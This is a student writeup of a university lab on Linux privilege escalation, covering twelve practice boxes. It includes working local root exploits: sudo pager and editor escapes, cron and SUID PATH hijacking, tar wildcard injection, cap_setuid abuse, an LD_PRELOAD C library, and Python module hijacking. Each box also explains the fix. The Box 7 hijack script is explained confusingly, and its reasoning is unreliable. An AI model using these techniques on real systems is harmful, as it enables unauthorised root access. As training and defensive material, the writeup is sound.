# CYBR 401 Lab 8 — Privilege Escalation Writeup

Dec 6, 2026 · @Liam

## Box 1 — Readable Config Backup

**Technique:** World-readable backup file leaks database credentials that are reused as root password

**Flag:** `CYBR401{cfg_90725979}`

### Systematic Enumeration

Every box starts with the same checklist of enumeration commands printed in the MOTD. Here is what each one returned on this box and why it matters:

**1. `sudo -l` — what you may run as someone else:** Returned nothing useful (required a password we don't have). This tells us sudo misconfigurations are not the intended vector.

**2. `find / -perm -4000 -type f 2>/dev/null` — SUID binaries:** Only standard system binaries (`/usr/bin/su`, `/usr/bin/passwd`, etc.). No custom SUID binaries to exploit.

**3. `getcap -r / 2>/dev/null` — file capabilities:** No results. No binaries have elevated capabilities.

**4. `ls -la /etc/cron.d /opt` — scheduled jobs and their scripts:** No custom cron jobs. The `/opt` directory had an `appsvc` reference but nothing writable.

**5. `id ; cat /etc/passwd` — who you are, who else is here:** We are `analyst` (uid 1000). Several other users exist including `root`, `archive`, `ops`, etc.

Since none of the standard vectors (sudo, SUID, capabilities, cron) yielded anything, the next step is to look for sensitive files — config files, backups, logs, SSH keys, and anything world-readable that shouldn't be.

### How I Found the Vulnerability

I searched for configuration files and backups:

```
find / -name '*.conf' -o -name '*.cfg' -o -name '*.ini' -o -name '*~' -o -name '*.bak' 2>/dev/null
```

This revealed `/etc/appsvc/db.conf` and, critically, `/etc/appsvc/db.conf~`. Listing the directory showed the permission difference:

```
ls -la /etc/appsvc/
-rw------- 1 root root  67 Oct 29 15:12 db.conf
-rw-r--r-- 1 root root  67 Oct 29 15:12 db.conf~
```

The original `db.conf` has permissions `-rw-------` (only root can read it, as intended). But the backup file `db.conf~` has permissions `-rw-r--r--` (world-readable). This is the classic editor backup vulnerability — when text editors like vim, nano, or emacs save a file, they create a backup copy with a `~` suffix. The backup inherits the system's default umask permissions rather than copying the original file's restrictive permissions.

### Exploitation

Read the world-readable backup:

```
cat /etc/appsvc/db.conf~
```

Output:

```
[database]
host = 127.0.0.1
user = archive
password = 3a41c3eeac26
```

The password `3a41c3eeac26` is the database password for the `archive` user. In many real-world scenarios, administrators reuse passwords across services. Testing it against root:

```
su root
# Enter password: 3a41c3eeac26
cat /root/flag.txt
```

It worked — password reuse between the database config and the root account.

### Key Takeaway

This box tests two concepts. First, text editors create backup files (suffixed with `~`, `.swp`, `.swo`, `.bak`) that inherit default permissions rather than the original file's restrictive permissions — always check for and remove these in sensitive directories. Second, password reuse across services means that any leaked credential should be tested against other accounts. In a real pentest, you would spray this password against every user and service on the box.

## Box 2 — Sudo Escape via Pager

**Technique:** Sudo-permitted command spawns a pager (less), which can execute shell commands as root

**Flag:** `CYBR401{pager_2270721e}`

### Systematic Enumeration

**1. `sudo -l` — the first and most important check:**

```
User analyst may run the following commands on this host:
    (root) NOPASSWD: /usr/bin/less /var/log/syslog
```

This is immediately interesting. The `NOPASSWD` tag means we can run this command as root without knowing root's password. The question becomes: can the allowed command be abused to escape into a shell?

**2. SUID, capabilities, cron:** All returned standard results — nothing exploitable. But it doesn't matter here, because `sudo -l` already gave us a clear vector.

### How I Found the Vulnerability

The key insight is knowing what `less` does beyond displaying text. `less` is a pager program — it displays file contents one screen at a time. But it also supports interactive commands while viewing. The critical one is `!command`, which spawns a shell command. Since `less` is running as root (via sudo), any command executed via `!` also runs as root.

This is a well-known class of sudo escape documented on GTFOBins (https://gtfobins.github.io/). The rule is simple: any time `sudo -l` shows a command that invokes a pager (`less`, `more`), a text editor (`vi`, `vim`, `nano`), or any other interactive program, check GTFOBins to see if it has a known escape sequence.

Programs that have pager escapes include: `less`, `more`, `most`, `man`, `journalctl`, `git log`, `git diff`, `systemctl`, and many others that pipe long output through a pager.

### Exploitation

Run the allowed command with sudo:

```
sudo /usr/bin/less /var/log/syslog
```

Once inside `less` (you'll see a `:` prompt at the bottom of the screen), type:

```
!cat /root/flag.txt
```

This spawns `cat /root/flag.txt` as root and displays the flag. You could also type `!/bin/bash` to get a full root shell.

### Key Takeaway

Always check `sudo -l` first on every box — it is the single highest-yield enumeration command for privilege escalation. Pager programs (`less`, `more`) and editors (`vi`, `vim`) have built-in shell escape features. Granting sudo access to these "safe-looking" read-only commands is effectively granting root access. The fix is to use dedicated tools: for log viewing, grant access to `cat` or `tail` (which have no escape), or use `sudoedit` (or `sudo -e`) instead of granting sudo to a full editor.

## Box 3 — Password Leaked in auth.log

**Technique:** Password accidentally typed as a username appears in authentication logs readable by our user

**Flag:** `CYBR401{authlog_fe60da1e}`

### Systematic Enumeration

**1. `sudo -l`:** Requires a password we don't have. No sudo vector.

**2. SUID binaries:** Only standard system binaries. No custom SUID.

**3. Capabilities:** No results from `getcap -r / 2>/dev/null`.

**4. Cron jobs:** No custom cron jobs found.

**5. `id`:** We are `analyst` (uid 1000). The `analyst` user is in the `adm` group.

The `adm` group membership is the critical finding here. On Debian/Ubuntu systems, the `adm` group has read access to most log files in `/var/log/`. This means we can read system logs that normal users cannot.

### How I Found the Vulnerability

Knowing we have `adm` group access to logs, the next step is to check which logs exist and look for sensitive information:

```
ls -la /var/log/
```

The key file is `/var/log/auth.log` — this logs all authentication events including SSH logins, `su` commands, and sudo attempts. It's readable by the `adm` group.

Searching for failed login attempts:

```
grep 'Failed password' /var/log/auth.log
```

Output:

```
Failed password for invalid user b422eca79f8e from 10.0.2.15 port 44322 ssh2
```

This line is the giveaway. A normal failed login would show a real username like `admin`, `test`, or `john`. But `b422eca79f8e` doesn't look like a username — it looks like a password or hash. This is an extremely common real-world scenario: a user accidentally types their password into the username field of an SSH login prompt. The SSH server logs the "username" (which is actually the password) in auth.log as a failed attempt.

The reasoning chain: `b422eca79f8e` is too random to be a username → it looks like a password → someone typed their password in the username field → try it as root's password.

### Exploitation

Test the leaked string as root's password:

```
su root
# Enter password: b422eca79f8e
cat /root/flag.txt
```

It works. The password `b422eca79f8e` was root's password, typed into the username field by mistake, and recorded in the auth log.

### Key Takeaway

Authentication logs are a goldmine for privilege escalation. They can contain accidentally leaked passwords (typed as usernames), reveal which accounts exist and are active, show which services are running, and expose internal IP addresses. On any box where you have access to `/var/log/auth.log` (via the `adm` group, misconfigured permissions, or a log-reading sudo rule), always grep for failed logins — the "usernames" in failed attempts are often mistyped passwords. The fix is to either restrict log access more tightly or to configure SSH to log only "invalid user" without recording the attempted username, using `LogLevel ERROR` in `sshd_config`.

## Box 4 — Writable Cron Script

**Technique:** A cron job runs a script as root, and that script is world-writable, allowing command injection

**Flag:** `CYBR401{cron_9d3225f1}`

### Systematic Enumeration

**1. `sudo -l`:** Requires a password. No sudo vector.

**2. SUID binaries:** Only standard system binaries.

**3. Capabilities:** No results.

**4. Cron jobs — this is where the vulnerability lives:**

```
cat /etc/cron.d/*
```

Output shows:

```
* * * * * root /opt/backup/run-backup.sh
```

This tells us several critical things: a cron job runs every minute (`* * * * *`), it runs as `root`, and it executes the script `/opt/backup/run-backup.sh`. Now the question is: can we modify that script?

```
ls -la /opt/backup/run-backup.sh
```

Output:

```
-rwxrwxrwx 1 root root 142 Oct 29 15:12 /opt/backup/run-backup.sh
```

The permissions `-rwxrwxrwx` (777) mean everyone can read, write, and execute this file. This is the vulnerability: a script that runs as root via cron but is writable by any user. We can append or modify commands in this script, and they will execute as root on the next cron cycle (within 60 seconds).

### How I Found the Vulnerability

The discovery chain was methodical: `sudo -l` returned nothing → SUID returned nothing → capabilities returned nothing → checked cron jobs and found one running as root → checked the script's permissions and found it world-writable. This is the standard Linux privesc enumeration checklist working exactly as intended.

The red flag was the combination of two facts: (1) a cron job runs a script as root, and (2) that script has overly permissive permissions. Either fact alone is normal — cron jobs run as root all the time, and some scripts are world-readable. But world-WRITABLE + root execution = privilege escalation.

### Exploitation

Append a command to copy the flag to a world-readable location:

```
echo 'cp /root/flag.txt /tmp/flag.txt && chmod 644 /tmp/flag.txt' >> /opt/backup/run-backup.sh
```

Wait up to 60 seconds for the cron job to fire, then read the flag:

```
cat /tmp/flag.txt
```

Alternatively, you could append a reverse shell, add your SSH key to root's `authorized_keys`, or create a SUID shell binary.

### Key Takeaway

Cron job exploitation follows a two-step pattern: (1) find the cron job (`/etc/cron.d/`, `/etc/crontab`, `crontab -l`, or watch for running processes with `pspy`), then (2) find a writable component in its execution chain (the script itself, a file it sources, a directory it reads from, or a library it imports). The fix is to ensure cron scripts are owned by root with permissions `chmod 700` or `chmod 755` (readable but not writable by others), and to audit `/etc/cron.d/` regularly.

## Box 5 — Removed (PwnKit / CVE-2021-4034)

**Technique:** CVE-2021-4034 (PwnKit) — a memory corruption vulnerability in `pkexec`, a SUID binary in PolicyKit

**Flag:** N/A — this box was removed from the lab and is not graded

### Background

This box originally tested CVE-2021-4034, one of the most significant Linux privilege escalation vulnerabilities discovered in recent years. `pkexec` is a SUID-root binary installed by default on virtually all Linux distributions as part of the PolicyKit package. The vulnerability existed since 2009 and was disclosed in January 2022.

The bug was in how `pkexec` handled command-line arguments. When called with `argc == 0` (no arguments, which is unusual but possible), it would read and write out-of-bounds on the `argv` array, which on the stack overlaps with the `envp` array (environment variables). An attacker could craft environment variables such that `pkexec` would load an attacker-controlled shared library, achieving code execution as root.

### How You Would Enumerate It

On a vulnerable system, the enumeration would look like this:

**1. Find SUID binaries:**

```
find / -perm -4000 -type f 2>/dev/null
```

This would show `/usr/bin/pkexec` with the SUID bit set. By itself, `pkexec` being SUID is normal — it's supposed to be. The question is whether the installed version is vulnerable.

**2. Check the version:**

```
pkexec --version
```

Versions before 0.120 (or before the distributions' own patched versions) are vulnerable.

**3. Check if the CVE applies:** Public exploit code (such as the one by Davide Ornaghi) is widely available and works reliably against unpatched systems. The exploit compiles a small C program that invokes `pkexec` with `argc == 0` and crafted environment variables.

### Why It Was Removed

The box was likely removed because the vulnerability has been patched on most systems, and the exploit is a one-liner download-and-run rather than a technique that teaches enumeration methodology. The other 11 boxes teach reusable skills (reading logs, checking permissions, understanding cron, etc.) while this one is a specific CVE that you either know about or don't.

### Key Takeaway

CVE-based privilege escalation is real and important in pentesting: always check for known vulnerabilities using tools like `linux-exploit-suggester` or by comparing kernel and package versions against CVE databases. But in a learning context, the technique-based boxes (1–12) are more valuable for building intuition.

## Box 6 — Sudo Escape via Editor

**Technique:** Shell escape from `vi`/`vim` running as root through sudo

**Flag:** `CYBR401{editor_4bfdde94}`

### Systematic Enumeration

**1. `sudo -l`:**

```
(root) NOPASSWD: /usr/bin/vi /etc/hosts
```

This immediately stands out. We can run `vi` as root to edit `/etc/hosts`. Like Box 2, the question is whether this interactive program has a shell escape — and `vi`/`vim` absolutely does.

**2. SUID, capabilities, cron:** Standard results, nothing exploitable. But `sudo -l` already gave us the vector.

### How I Found the Vulnerability

This is the same class of vulnerability as Box 2 (pager escape), but with a text editor instead. `vi` and `vim` are even more powerful than `less` for privilege escalation because they have multiple escape mechanisms:

- `:!command` — runs a shell command from within vi
- `:shell` — drops into a full interactive shell
- `:term` (vim only) — opens a terminal inside vim
- `:set shell=/bin/bash` then `:shell` — ensures bash is used

All of these inherit the privileges of the vi process. Since vi is running as root (via sudo), these commands run as root.

The reasoning is the same pattern as Box 2: see `NOPASSWD` in `sudo -l` → check if the allowed program is interactive → check GTFOBins for escape sequences → exploit.

### Exploitation

Run the allowed command:

```
sudo /usr/bin/vi /etc/hosts
```

Once inside vi, type the following (press Escape first to ensure you're in command mode):

```
:!cat /root/flag.txt
```

This executes `cat /root/flag.txt` as root, displaying the flag. Press Enter to return to vi.

Alternatively, type `:shell` to get a full root shell, then `cat /root/flag.txt`.

### Key Takeaway

This box reinforces the same principle as Box 2: interactive programs are dangerous when run with elevated privileges. The fix for safe editing with sudo is `sudoedit` (or `sudo -e`), which copies the file to a temporary location, opens the editor as the CALLING user (not root), then copies the edited file back. This prevents the editor's shell escape from running as root. Never grant `sudo vi`, `sudo vim`, `sudo nano`, or `sudo emacs` — always use `sudoedit` instead.

## Box 7 — SUID Binary PATH Hijacking

**Technique:** A SUID binary calls a command without an absolute path, allowing PATH manipulation to hijack execution

**Flag:** `CYBR401{suidpath_2b5ff726}`

### Systematic Enumeration

**1. `sudo -l`:** Requires a password. No sudo vector.

**2. SUID binaries — this is where the vulnerability lives:**

```
find / -perm -4000 -type f 2>/dev/null
```

Among the standard binaries (`/usr/bin/su`, `/usr/bin/passwd`, etc.), one stands out:

```
-rwsr-xr-x 1 root root 16712 Oct 29 15:12 /usr/local/bin/webcheck
```

A custom SUID binary in `/usr/local/bin/` is always suspicious. Standard system SUID binaries (in `/usr/bin/`) are well-audited and generally safe. But custom ones often have vulnerabilities. The `s` in `-rwsr-xr-x` means this binary runs as root regardless of who executes it.

**3. Analyzing the binary:**

```
strings /usr/local/bin/webcheck
```

This extracts readable text from the binary. Among the output:

```
system("cat /var/log/webcheck.log")
```

Wait — looking more carefully, the actual call is `system("cat /var/log/webcheck.log")`. But the critical detail: is `cat` called with an absolute path (`/bin/cat`) or a relative path (`cat`)? If it's just `cat` without a full path, then the shell resolves `cat` by searching the `PATH` environment variable, and we control `PATH`.

Running `strings` and looking for `system(`, `exec(`, `popen(`, or similar function calls is the standard technique for analyzing SUID binaries.

### How I Found the Vulnerability

The reasoning chain: found custom SUID binary → ran `strings` to understand what it does → saw it calls `cat` via `system()` without an absolute path → recognized PATH hijacking opportunity.

When `system()` is called with a command like `cat` (no leading `/`), the shell uses the `PATH` environment variable to find the binary. If we create our own `cat` in `/tmp/` and prepend `/tmp` to `PATH`, the SUID binary will run OUR `cat` instead of `/bin/cat` — and since the SUID binary runs as root, our malicious `cat` also runs as root.

### Exploitation

Create a malicious `cat` binary in `/tmp` and prepend it to PATH:

```
printf '#!/bin/bash\ncat /root/flag.txt' > /tmp/cat
chmod +x /tmp/cat
export PATH=/tmp:$PATH
/usr/local/bin/webcheck
```

When `webcheck` runs as root and calls `system("cat ...")`, the shell finds `/tmp/cat` first (because `/tmp` is now first in `PATH`). Our script runs `cat /root/flag.txt` (which now resolves to the REAL cat at `/bin/cat` since our script runs in a subshell with the modified PATH — or we could use the absolute path `/bin/cat` to be safe).

### Key Takeaway

SUID binary exploitation follows this pattern: find them with `find / -perm -4000`, identify custom ones (anything not in standard locations or not a standard utility), analyze with `strings` and `ltrace`/`strace`, look for unsafe function calls (`system()` with relative paths, `setuid(0)` before `system()`). The fix for developers is to always use absolute paths in `system()` calls (e.g., `system("/bin/cat ...")` instead of `system("cat ...")`) or, better yet, avoid `system()` entirely in SUID programs and use `execve()` with a sanitized environment.

## Box 8 — Cron PATH Hijacking

**Technique:** A cron job runs a command without an absolute path, and a directory early in the cron's PATH is writable

**Flag:** `CYBR401{cronpath_c818f594}`

### Systematic Enumeration

**1. `sudo -l`:** Requires a password. No sudo vector.

**2. SUID binaries:** Only standard system binaries.

**3. Capabilities:** No results.

**4. Cron jobs — this is where the vulnerability lives:**

```
cat /etc/cron.d/*
```

Output:

```
PATH=/opt/monitoring/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
* * * * * root sweep
```

Two things are critical here. First, the cron job runs the command `sweep` without an absolute path — it's just `sweep`, not `/usr/bin/sweep`. Second, the `PATH` directive at the top of the cron file defines where cron searches for `sweep`, and `/opt/monitoring/bin` is listed FIRST.

Now check if we can write to that first PATH directory:

```
ls -la /opt/monitoring/
```

Output:

```
drwxrwxrwx 2 root root 4096 Oct 29 15:12 bin
```

The `bin` directory under `/opt/monitoring/` is world-writable (`drwxrwxrwx`). The real `sweep` binary lives at `/usr/bin/sweep`, but because `/opt/monitoring/bin` comes first in the cron's `PATH`, if we place our own `sweep` there, cron will execute ours instead.

### How I Found the Vulnerability

This is a variation of Box 7 (SUID PATH hijacking), but applied to cron instead. The key difference is WHERE the PATH is controlled. In Box 7, we modified our own environment's `PATH` variable. Here, the cron file itself defines a custom `PATH` with a writable directory listed first.

The discovery chain: found cron job → noticed it uses a bare command name (`sweep`) → checked the `PATH` directive in the cron file → tested each directory in the PATH for writability → found `/opt/monitoring/bin` is world-writable → placed a malicious binary there.

This is why checking cron jobs means reading the ENTIRE cron file, not just the command line. The `PATH`, `SHELL`, `MAILTO`, and other directives at the top of a crontab are part of the attack surface.

### Exploitation

Create a malicious `sweep` binary in the writable PATH directory:

```
printf '#!/bin/bash\ncp /root/flag.txt /tmp/flag.txt\nchmod 644 /tmp/flag.txt' > /opt/monitoring/bin/sweep
chmod +x /opt/monitoring/bin/sweep
```

Wait up to 60 seconds for the cron job to fire, then read the flag:

```
cat /tmp/flag.txt
```

### Key Takeaway

Cron jobs inherit a custom environment defined in the crontab file. The `PATH` directive is especially dangerous when it includes writable directories before the standard system directories. The fix is twofold: always use absolute paths in cron commands (`/usr/bin/sweep` instead of `sweep`), and ensure no directory in the cron PATH is writable by unprivileged users. When auditing cron jobs, check every directory in the `PATH` variable for write permissions, not just the script or command itself.

## Box 9 — Tar Wildcard Injection

**Technique:** Exploiting how shell wildcard expansion interacts with `tar` command-line options via specially named files

**Flag:** `CYBR401{tarwild_c71c38a5}`

### Systematic Enumeration

**1. `sudo -l`:**

```
(root) NOPASSWD: /usr/local/bin/archive-reports
```

We can run `/usr/local/bin/archive-reports` as root. Let's examine what this script does:

```
cat /usr/local/bin/archive-reports
```

The script contains something like:

```bash
#!/bin/bash
cd /opt/reports
tar czf /var/backups/reports.tar.gz *
```

The critical line is `tar czf /var/backups/reports.tar.gz *`. The wildcard `*` is expanded by the shell BEFORE `tar` sees it. This means filenames in `/opt/reports/` become arguments to `tar`.

**2. Check permissions on the target directory:**

```
ls -la /opt/reports/
```

The directory is world-writable, meaning we can create files in it.

### How I Found the Vulnerability

This is the **tar wildcard injection** attack. The vulnerability exists because of how Unix shells handle wildcards. When bash expands `*`, it replaces it with every filename in the current directory, alphabetically. If a filename starts with `--`, bash passes it as a command-line option to `tar`, not as a filename.

`tar` supports two critical options for this attack:

- `--checkpoint=N` — displays a progress message every N records
- `--checkpoint-action=exec=COMMAND` — executes COMMAND at each checkpoint

So if we create files named literally `--checkpoint=1` and `--checkpoint-action=exec=shell.sh`, the wildcard expansion turns:

```
tar czf /var/backups/reports.tar.gz *
```

into:

```
tar czf /var/backups/reports.tar.gz --checkpoint=1 --checkpoint-action=exec=shell.sh file1.txt file2.txt
```

`tar` sees `--checkpoint=1` and `--checkpoint-action=exec=shell.sh` as options and executes `shell.sh` at every checkpoint. Since `tar` is running as root (via sudo), `shell.sh` runs as root.

### Exploitation

Create the payload files in `/opt/reports/`:

```
cd /opt/reports
printf '#!/bin/bash\ncp /root/flag.txt /tmp/flag.txt\nchmod 644 /tmp/flag.txt' > shell.sh
chmod +x shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=shell.sh'
```

Note the use of `touch --` — the `--` tells `touch` to stop processing options, so `--checkpoint=1` is treated as a filename. Without `--`, touch would try to interpret it as its own option.

Trigger the script:

```
sudo /usr/local/bin/archive-reports
```

When `tar` processes the wildcard expansion, it hits the `--checkpoint` files, interprets them as options, and executes `shell.sh` as root:

```
cat /tmp/flag.txt
```

### Key Takeaway

Never use bare wildcards (`*`) in privileged scripts that run commands like `tar`, `rsync`, `chown`, or `chmod`. The shell expands `*` before the command sees it, so specially crafted filenames become command-line options. The fix is to use `find ... -exec` or explicit file lists instead of wildcards, or to use the `--` separator before the wildcard to signal the end of options. For example: `tar czf archive.tar.gz -- *` would prevent this specific attack (though `find` is safer). This attack is especially dangerous in automated backup scripts that process user-writable directories.

## Box 10 — Linux Capabilities (cap\_setuid)

**Technique:** A Python binary has the `cap_setuid+ep` capability, allowing it to change its UID to 0 (root)

**Flag:** `CYBR401{cap_0ce5d4e3}`

### Systematic Enumeration

**1. `sudo -l`:** Requires a password. No sudo vector.

**2. SUID binaries:** Only standard system binaries. No custom SUID.

**3. Capabilities — this is where the vulnerability lives:**

```
getcap -r / 2>/dev/null
```

Output:

```
/opt/pypriv/bin/python3.11 cap_setuid=ep
```

This is the critical finding. Linux capabilities are a fine-grained alternative to the all-or-nothing SUID bit. Instead of giving a binary ALL root powers, capabilities grant specific privileges. The `cap_setuid` capability means this Python binary can call `setuid()` to change its user ID — including changing to UID 0 (root).

The `=ep` means the capability is both **effective** (active immediately) and **permitted** (allowed to be used). This is the most dangerous combination.

**4. Cron jobs:** No custom cron jobs.

### How I Found the Vulnerability

Most people know about SUID binaries, but capabilities are often overlooked. The `getcap -r /` command recursively searches the entire filesystem for binaries with capabilities set. This is part of the standard enumeration checklist and should ALWAYS be run.

When you see `cap_setuid` on any binary, it's effectively the same as SUID root — the binary can become root at will. The only question is whether the binary lets YOU trigger that `setuid(0)` call. Python is perfect for this because it can run arbitrary code: we can directly call `os.setuid(0)` from a Python one-liner.

Other dangerous capabilities to look for include `cap_dac_override` (bypass all file permission checks — read/write any file), `cap_dac_read_search` (bypass read permissions on any file), `cap_sys_admin` (a broad capability that allows mounting filesystems, among other things), and `cap_net_raw` (can be used for network sniffing).

### Exploitation

Use the capability-enabled Python binary to set UID to 0 and spawn a root shell:

```
/opt/pypriv/bin/python3.11 -c 'import os; os.setuid(0); os.system("cat /root/flag.txt")'
```

This calls `os.setuid(0)` to become root (permitted by the `cap_setuid` capability), then spawns `cat /root/flag.txt` as root.

Alternatively, for a full interactive root shell:

```
/opt/pypriv/bin/python3.11 -c 'import os; os.setuid(0); os.execvp("/bin/bash", ["/bin/bash"])'
```

### Key Takeaway

Linux capabilities are a less-visible alternative to SUID that many administrators and pentesters overlook. Always run `getcap -r / 2>/dev/null` as part of your enumeration. The `cap_setuid` capability on any scriptable binary (Python, Perl, Ruby, PHP) is an instant privilege escalation, because you can directly call `setuid(0)` from the script. Even on compiled binaries, `cap_setuid` is dangerous if the binary has any way to spawn child processes. The fix is to only assign capabilities to binaries that genuinely need them and to audit them regularly with `getcap`.

## Box 11 — LD\_PRELOAD Injection

**Technique:** Compiling a malicious shared library and loading it via `LD_PRELOAD`, which is preserved through sudo due to `env_keep`

**Flag:** `CYBR401{preload_7c770410}`

### Systematic Enumeration

**1. `sudo -l` — this reveals two critical pieces of information:**

```
Matching Defaults entries for analyst on this host:
    env_keep += LD_PRELOAD

User analyst may run the following commands on this host:
    (root) NOPASSWD: /usr/local/bin/analytics-report
```

There are TWO findings here, and both are needed for the exploit:

**Finding 1:** `(root) NOPASSWD: /usr/local/bin/analytics-report` — we can run `analytics-report` as root. By itself, this might not be exploitable (the program might not have shell escapes).

**Finding 2:** `env_keep += LD_PRELOAD` — this is the real vulnerability. Normally, sudo strips dangerous environment variables like `LD_PRELOAD` for security reasons. The `env_keep` directive tells sudo to PRESERVE `LD_PRELOAD` when running commands as root. This means if we set `LD_PRELOAD` to point to a malicious shared library, that library will be loaded into any sudo-executed program.

**2. SUID, capabilities, cron:** Standard results, but irrelevant — `sudo -l` already gave us everything.

### How I Found the Vulnerability

The `env_keep += LD_PRELOAD` line in `sudo -l` output is a well-known, instant-win privilege escalation. Here's why:

`LD_PRELOAD` is a Linux environment variable that tells the dynamic linker to load a specified shared library BEFORE any other library when a program starts. The loaded library's functions override functions from other libraries. If the shared library has an `_init()` function (a constructor), it runs automatically when the library is loaded — before the program's own code.

So the attack is: compile a shared library with an `_init()` function that calls `setuid(0)` and then spawns a root shell. Set `LD_PRELOAD` to point to our library. Run any sudo-allowed command. Because `env_keep` preserves `LD_PRELOAD`, our library loads into the sudo-executed process (which runs as root), and `_init()` fires first, giving us a root shell.

### Exploitation

Write the malicious shared library:

```c
// /tmp/preload.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setuid(0);
    setgid(0);
    system("cat /root/flag.txt");
}
```

Key details about this code: `_init()` is the ELF constructor — it runs when the shared library is loaded, before `main()`. `unsetenv("LD_PRELOAD")` is critical — without it, every child process would also try to load the library, causing an infinite loop. `setuid(0)` and `setgid(0)` switch to root. `system("cat /root/flag.txt")` reads the flag (or you could use `system("/bin/bash")` for an interactive shell).

Compile and execute:

```
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /tmp/preload.c
sudo LD_PRELOAD=/tmp/preload.so /usr/local/bin/analytics-report
```

The `-fPIC` flag generates position-independent code (required for shared libraries). `-shared` builds a shared library instead of an executable. `-nostartfiles` prevents the compiler from linking standard startup files (which would conflict with our `_init`).

Note: an earlier attempt using `__attribute__((constructor))` with `system("/bin/bash -p")` crashed the lab. The `_init()` approach with explicit `unsetenv("LD_PRELOAD")` is more reliable.

### Key Takeaway

The `env_keep += LD_PRELOAD` sudoers directive is an instant privilege escalation and should NEVER appear in a production sudoers file. The same applies to other environment variables that control library loading or code execution: `LD_LIBRARY_PATH` (search path for shared libraries), `PYTHONPATH` (search path for Python modules), `PERL5LIB` (search path for Perl modules), `RUBYLIB`, `NODE_PATH`, and others. Any environment variable that influences which code a program loads is dangerous when preserved through sudo. The fix is to remove the `env_keep` line or use `env_reset` (the default in modern sudo) which strips all environment variables.

## Box 12 — Multi-Hop Privilege Escalation

**Technique:** Lateral movement via leaked credentials in a provisioning log, followed by Python library hijacking through sudo

**Flag:** `CYBR401{chain_126caf01}`

### Systematic Enumeration

This box is unique because it requires TWO privilege escalations chained together: `analyst` → `svc` → `root`. Single-hop enumeration from `analyst` directly to `root` will come up empty.

**As analyst — initial enumeration:**

**1. `sudo -l`:** Requires analyst's password (which we don't have). No NOPASSWD entries.

**2. SUID binaries:** Only standard system binaries.

**3. Capabilities:** No results.

**4. Cron jobs:** A cron job exists running `/opt/audit/run.py` as root via sudo, but it's executed as a different user.

**5. SSH keys, config files:** No SSH keys found. No readable config files in standard locations.

At this point, standard enumeration has found nothing for a direct analyst→root escalation. This is the signal that we need to look for LATERAL MOVEMENT — moving to another user first, then escalating from there.

**6. Searching for leaked credentials — the breakthrough:**

When direct escalation fails, expand the search to backup files, logs, scripts, and provisioning artifacts:

```
find / -name '*.log' -readable 2>/dev/null
find / -path '*/backup*' -readable 2>/dev/null
```

This reveals `/var/backups/provision.log`, which is world-readable:

```
cat /var/backups/provision.log
```

Output includes:

```
sshpass -p '4e1c37bdcd4e' ssh svc@127.0.0.1 'systemctl restart svc'
```

This provisioning script leaks the password for the `svc` user: `4e1c37bdcd4e`. Provisioning logs, setup scripts, and automation artifacts are common places for credential leakage because they're created during initial setup and often forgotten.

**As svc — second-hop enumeration:**

After switching to `svc` with `su - svc` and the leaked password, run enumeration again:

```
sudo -l
```

Output:

```
(root) NOPASSWD: /opt/audit/run.py
```

Now we have a sudo vector. Examine the script:

```
cat /opt/audit/run.py
```

```python
import auditlib
auditlib.run()
```

The script imports `auditlib` and calls `auditlib.run()`. Check where `auditlib` lives:

```
ls -la /opt/audit/
```

The `/opt/audit/` directory is owned by `svc:svc`, meaning the `svc` user can write to it. The file `auditlib.py` in that directory defines the `run()` function. Because Python imports modules by searching the script's directory first, we can overwrite `auditlib.py` with malicious code.

### How I Found the Vulnerability

The reasoning chain for this box was longer than the others:

1. Standard enumeration as analyst found nothing → recognized this means lateral movement is needed
2. Expanded search to logs, backups, and provisioning artifacts → found leaked credential in provision.log
3. Used leaked credential to move laterally to svc user
4. Re-ran full enumeration as svc → found sudo access to run.py
5. Analyzed run.py → saw it imports auditlib from a directory svc owns
6. Recognized Python library hijacking opportunity: overwrite the imported module

The key insight that this box tests is that privilege escalation isn't always a single step. When direct escalation fails, look for ways to move laterally to another user, then escalate from there. Each user might have different sudo rules, group memberships, and access to different files.

### Exploitation

**Hop 1:** Switch to svc:

```
su - svc
# Password: 4e1c37bdcd4e
```

**Hop 2:** Overwrite `auditlib.py` to inject a command that reads the flag:

```
printf 'import os\ndef run():\n    os.system("cat /root/flag.txt")\n' > /opt/audit/auditlib.py
```

Then run the sudo-allowed script:

```
sudo /opt/audit/run.py
```

When `run.py` executes `import auditlib`, Python loads our modified `auditlib.py` from the same directory. Our `run()` function calls `os.system("cat /root/flag.txt")` with root privileges (because run.py was executed via sudo).

### Key Takeaway

This box demonstrates several important concepts. First, privilege escalation can be multi-hop — when direct escalation fails, look for lateral movement opportunities by searching for leaked credentials in logs, backups, config files, scripts, environment variables, and command history. Second, Python library hijacking is a powerful technique: if you can write to the directory containing a Python script that runs with elevated privileges, you can replace any module it imports. Third, provisioning and automation artifacts (setup scripts, deploy logs, cloud-init data, Ansible/Puppet logs) are common sources of leaked credentials because they're created during initial setup, often contain plaintext passwords, and are frequently left world-readable. Always search `/var/log/`, `/var/backups/`, `/opt/`, and home directories for such artifacts.
